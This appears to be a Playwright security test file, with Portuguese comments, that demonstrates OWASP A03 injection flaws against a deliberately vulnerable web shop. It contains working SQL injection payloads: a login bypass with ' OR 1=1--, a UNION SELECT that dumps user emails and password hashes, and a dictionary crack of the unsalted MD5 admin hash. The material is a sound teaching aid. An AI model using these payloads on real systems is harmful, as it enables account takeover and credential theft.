import { test, expect } from '@playwright/test';
import { ADMIN_EMAIL, md5 } from '../utils/api';

/**
 * OWASP Top 10 2021 — A03: Injection
 *
 * Cada teste é uma prova de conceito automatizada: a asserção confirma que
 * a vulnerabilidade existe. Em um sistema real, a mesma verificação seria
 * invertida e viraria um teste de regressão de segurança.
 */
test.describe('A03 — Injeção', () => {
  test('VULN-001 SQL Injection no login permite entrar como administrador sem senha', async ({ request }) => {
    const res = await request.post('/rest/user/login', {
      data: { email: "' OR 1=1--", password: 'qualquer-coisa' },
    });

    expect(res.status()).toBe(200);
    const { authentication } = await res.json();
    expect(authentication.token).toBeTruthy();
    // A consulta adulterada retorna o primeiro usuário da tabela: o administrador
    expect(authentication.umail).toBe(ADMIN_EMAIL);
  });

  test('VULN-002 SQL Injection (UNION) na busca de produtos expõe e-mails e hashes de senha', async ({ request }) => {
    const payload =
      "qwert')) UNION SELECT id, email, password, '4', '5', '6', '7', '8', '9' FROM Users--";

    const res = await request.get('/rest/products/search', { params: { q: payload } });

    expect(res.status()).toBe(200);
    const rows: { name: string; description: string }[] = (await res.json()).data;
    const admin = rows.find((r) => r.name === ADMIN_EMAIL);
    expect(admin, 'linha do administrador vazada pela UNION').toBeDefined();
    expect(admin!.description).toMatch(/^[a-f0-9]{32}$/); // formato de hash MD5
    expect(rows.length).toBeGreaterThan(5);
  });

  test('VULN-003 senhas armazenadas com MD5 sem salt são quebráveis', async ({ request }) => {
    const payload =
      "qwert')) UNION SELECT id, email, password, '4', '5', '6', '7', '8', '9' FROM Users--";
    const res = await request.get('/rest/products/search', { params: { q: payload } });
    const rows: { name: string; description: string }[] = (await res.json()).data;
    const adminHash = rows.find((r) => r.name === ADMIN_EMAIL)!.description;

    // Ataque de dicionário com senhas comuns: MD5 sem salt é instantâneo de quebrar
    const dicionario = ['123456', 'password', 'admin', 'admin123', 'qwerty', 'letmein'];
    const quebrada = dicionario.find((senha) => md5(senha) === adminHash);

    expect(quebrada, 'senha do admin encontrada no dicionário').toBeDefined();
    test.info().annotations.push({ type: 'senha recuperada', description: quebrada! });
  });

  test('VULN-004 erro de banco de dados é exibido ao usuário', async ({ request }) => {
    const res = await request.get('/rest/products/search', { params: { q: "'" } });

    expect(res.status()).toBeGreaterThanOrEqual(500);
    // A mensagem revela o banco usado e detalhes da consulta, o que ajuda o atacante
    expect(await res.text()).toContain('SQLITE_ERROR');
  });
});
